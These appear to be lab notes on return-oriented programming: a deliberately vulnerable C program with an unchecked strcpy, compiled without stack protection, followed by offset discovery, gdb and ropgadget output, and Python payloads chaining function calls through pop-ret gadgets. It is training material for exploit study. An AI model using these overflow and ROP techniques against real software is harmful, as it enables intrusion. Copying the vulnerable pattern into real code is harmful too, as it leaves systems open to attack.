https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/rop-chaining-return-oriented-programming

# 1st rop Chain:

rop1a.c<br>
`#include <stdio.h>`<br>
`#include <string.h>`<br>
<br>
`void rop1() `<br>
`{`<br>
    `printf("ROP 1!\n");`<br>
`}`<br>
`void rop2() {`<br>
    `printf("ROP 2!\n");`<br>
`}`<br>
`void rop3() {`<br>
    `printf("ROP 3!\n");`<br>
`}`<br>
`void vulnerable(char* string) `<br>
`{`<br>
    `char buffer[100];`<br>
    `strcpy(buffer, string);`<br>
`}`<br>
`int main(int argc, char** argv) `<br>
`{`<br>
    `vulnerable(argv[1]);`<br>
    `return 0;`<br>
`}`<br>

 ┌──(kali㉿kali)-[~/rop]<br>
 └─$ gcc -m32 -fno-stack-protector -z execstack rop1a.c -o rop1a<br>
 ┌──(kali㉿kali)-[~/rop]<br>
 └─$ ./rop1a $(cyclic 200)<br>
 zsh: segmentation fault  ./rop1a $(cyclic 200)<br>
                                                                                                                             
 ┌──(kali㉿kali)-[~/rop]<br>
 └─$ sudo dmesg |tail -n 2<br>
 [103682.385226] rop1a[870362]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 0 (core 0, socket 0)<br>
 [103682.385270] Code: Unable to access opcode bytes at 0x6261613a.<br>
                                                                                                                             
 ┌──(kali㉿kali)-[~/rop]<br>
 └─$ cyclic -l 0x62616164 <br>
 112<br>

**functions call:  rop1() --> rop2() --> rop3() --> exit() **<br>
**payload = AAAAs... + BBBB + &rop1 + &rop2 + &rop3 + &exit**<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q rop1a    <br>                                           
Reading symbols from rop1a...<br>
(No debugging symbols found in rop1a)<br>
gdb-peda$ b main<br>
Breakpoint 1 at 0x1257<br>
gdb-peda$ r<br>

Breakpoint 1, 0x56556257 in main ()<br>
gdb-peda$ p rop1<br>
$1 = {<text variable, no debug info>} 0x5655619d <rop1><br>
gdb-peda$ p rop2<br>
$2 = {<text variable, no debug info>} 0x565561c8 <rop2><br>
gdb-peda$ p rop3<br>
$3 = {<text variable, no debug info>} 0x565561f3 <rop3><br>
gdb-peda$ p exit<br>
$4 = {<text variable, no debug info>} 0xf7c3bc40 <exit><br>
gdb-peda$ <br>

payload = AAAAs... + BBBB + &rop1 + &rop2 + &rop3 + &exit<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ ./rop1a "$(python2 -c 'print "A"*108 + "BBBB" + "\x9d\x61\x55\x56" + "\xc8\x61\x55\x56" + "\xf3\x61\x55\x56" +  "\x40\xbc\xc3\xf7"')"<br>
ROP 1!<br>
ROP 2!<br>
ROP 3!<br>

# 2nd ROP Chain<br>
`rop1a.c`<br><br>
`#include <stdio.h>`<br>
`#include <string.h>`<br>
<br>
`void rop1() {`<br>
    `printf("ROP 1!\n");`<br>
`}`<br>
<br>
`void rop2(int a) {`<br>
    `printf("ROP 2: %x!\n", a);`<br>
`}`<br>
<br>
`void rop3(int a, int b) {`<br>
    `printf("ROP 3: %x, %x!\n", a, b);`<br>
`}`<br>

`void vulnerable(char* string) {`<br>
    `char buffer[100];`<br>
    `strcpy(buffer, string);`<br>
`}`<br>
<br>
`int main(int argc, char** argv) {`<br>
    `vulnerable(argv[1]);`<br>
    `return 0;`<br>
`}`<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ gcc -m32 -fno-stack-protector -z execstack rop1b.c -o rop1b<br>
                 <br>                                                                                                           
┌──(kali㉿kali)-[~/rop]<br>
└─$ ./rop1b $(cyclic 200)<br>
zsh: segmentation fault  ./rop1b $(cyclic 200)<br>
                 <br>                                                                                                           
┌──(kali㉿kali)-[~/rop]<br>
└─$ sudo dmesg |tail -n 2   <br>
[sudo] password for kali: <br>
[106640.325573] rop1b[894555]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 1 (core 1, socket 0)<br>
[106640.325834] Code: Unable to access opcode bytes at 0x6261613a.<br>
        <br>                                                                                                                    
┌──(kali㉿kali)-[~/rop]<br>
└─$ cyclic -l 0x62616164<br>
112<br>
        <br>                                                                                                                    
┌──(kali㉿kali)-[~/rop]<br>
└─$ <br>

**functions call:  rop1() --> rop2(int a) --> rop3(int a, int b) --> exit() <br>**
**payload = AAAAs... + BBBB + &rop1 + &rop2(int a) pop ret + rop2 arg1 + &rop3(int a, int b) +pop pop ret + rop3 arg1 + rop3 arg2 + &exit<br>**

./rop1b "$(python -c 'print "A"*108 + "BBBB" + "\xb9\x61\x55\x56" + "\xe4\x61\x55\x56" + "\x1e\x60\x55\x56" + "\xef\xbe\xef\xbe" + "\x12\x62\x55\x56" + "\x0a\x63\x55\x56" + "\xad\xde\xad\xde" + "\xd3\xc0\xd3\xc0" + "\x50\x29\xe0\xf7" ')"<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q rop1b<br>
Reading symbols from rop1b...<br>
(No debugging symbols found in rop1b)<br>
gdb-peda$ b main<br>
Breakpoint 1 at 0x1270<br>
gdb-peda$ r<br>
Breakpoint 1, 0x56556270 in main ()<br>
gdb-peda$ p rop1<br>
$1 = {<text variable, no debug info>} 0x565561ad <rop1><br>
gdb-peda$ p rop2<br>
$2 = {<text variable, no debug info>} 0x565561d8 <rop2><br>
gdb-peda$ p rop3<br>
$3 = {<text variable, no debug info>} 0x56556206 <rop3><br>
gdb-peda$ p exit<br>
$4 = {<text variable, no debug info>} 0xf7c3bc40 <exit><br>
<br>
gdb-peda$ ropgadget<br>
ret = 0x5655600a<br>
popret = 0x5655601e<br>
addesp_12 = 0x5655601b<br>
addesp_16 = 0x565560ee<br>
gdb-peda$ <br>
gdb-peda$ x/2i 0x5655601e<br>
   0x5655601e <_init+30>:       pop    ebx<br>
   0x5655601f <_init+31>:       ret<br>
   
gdb-peda$ ropgadget /usr/lib32/libc.so.6<br>
ret = 0xf7c230aa<br>
addesp_4 = 0xf7c243bb<br>
popret = 0xf7c231f5<br>
pop2ret = 0xf7c231f4<br>
pop3ret = 0xf7c2352b<br>
pop4ret = 0xf7c237df<br>
<br>
gdb-peda$ ropgadget /usr/lib32/ld-linux.so.2<br>
ret = 0xf7fca0b3<br>
popret = 0xf7fca0b2<br>
pop2ret = 0xf7fca0b1<br>
pop3ret = 0xf7fca0b0<br>
pop4ret = 0xf7fca1ba<br>

payload = AAAAs... + BBBB + &rop1 + &rop2(int a) pop ret + rop2 arg1 + &rop3(int a, int b) +pop pop ret + rop3 arg1 + rop3 arg2 + &exit<br>
./rop1b "$(python2 -c 'print "A"*108 + "BBBB" + "\xad\x61\x55\x56" + "\xd8\x61\x55\x56" + "\x1e\x60\x55\x56" + "\xef\xbe\xef\xbe" + "\x06\x62\x55\x56" + "\xb1\xa0\xfc\xf7" + "\xad\xde\xad\xde" + "\xd3\xc0\xd3\xc0" + "\x40\xbc\xc3\xf7" ')"<br>
ROP 1!<br>
ROP 2: beefbeef!<br>
ROP 3: deaddead, c0d3c0d3!<br>
./rop1b "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*108 + b"BBBB" + b"\xad\x61\x55\x56" + b"\xd8\x61\x55\x56" + b"\x1e\x60\x55\x56" + b"\xef\xbe\xef\xbe" + b"\x06\x62\x55\x56" + b"\xf4\x31\xc2\xf7" + b"\xad\xde\xad\xde" + b"\xd3\xc0\xd3\xc0" + b"\x40\xbc\xc3\xf7")')"<br>

==== python script ====<br>
`import struct`<br><br>
`'\\x' + '\\x'.join(x.encode('hex') for x in struct.pack('I', 0x565561d4)).encode("utf-8")`<br>
`'\\xd4\\x61\\x55\\x56'`<br>

`#!/usr/bin/env python`<br>
`import os`<br>
`import struct`<br>

`pop_ret = 0x5655601e`<br>
`pop_pop_ret = 0x5655630a`<br>
`rop1 = 0x565561b9`<br>
`rop2 = 0x565561e4`<br>
`rop3 = 0x56556212`<br>
`exit = 0xf7e02950`<br>
<br>
`# Build the stack`<br>
`# Overflow`<br>
`payload =  "A"*108`<br>
`payload += "BBBB"`<br>
<br>
`# Address of rop1()`<br>
`payload += struct.pack("I", rop1)`<br>
<br>
`# Address of rop2(), address of pop ret and an argument for rop2()`<br>
`payload += struct.pack("I", rop2)`<br>
`payload += struct.pack("I", pop_ret)`<br>
`payload += struct.pack("I", 0xbeefbeef)`<br>
<br>
`# Address of rop3(), adress of pop pop ret, and arguments 1 and 2`<br>
`payload += struct.pack("I", rop3)`<br>
`payload += struct.pack("I", pop_pop_ret)`<br>
`payload += struct.pack("I", 0xdeaddead)`<br>
`payload += struct.pack("I", 0xc0dec0de)`<br>
<br>
`# Address of exit()`<br><br>
`payload += struct.pack("I", exit)`<br><br>
<br>
`# Execute the full payload`<br>
`os.system("./rop1b '" + payload + "'")`<br>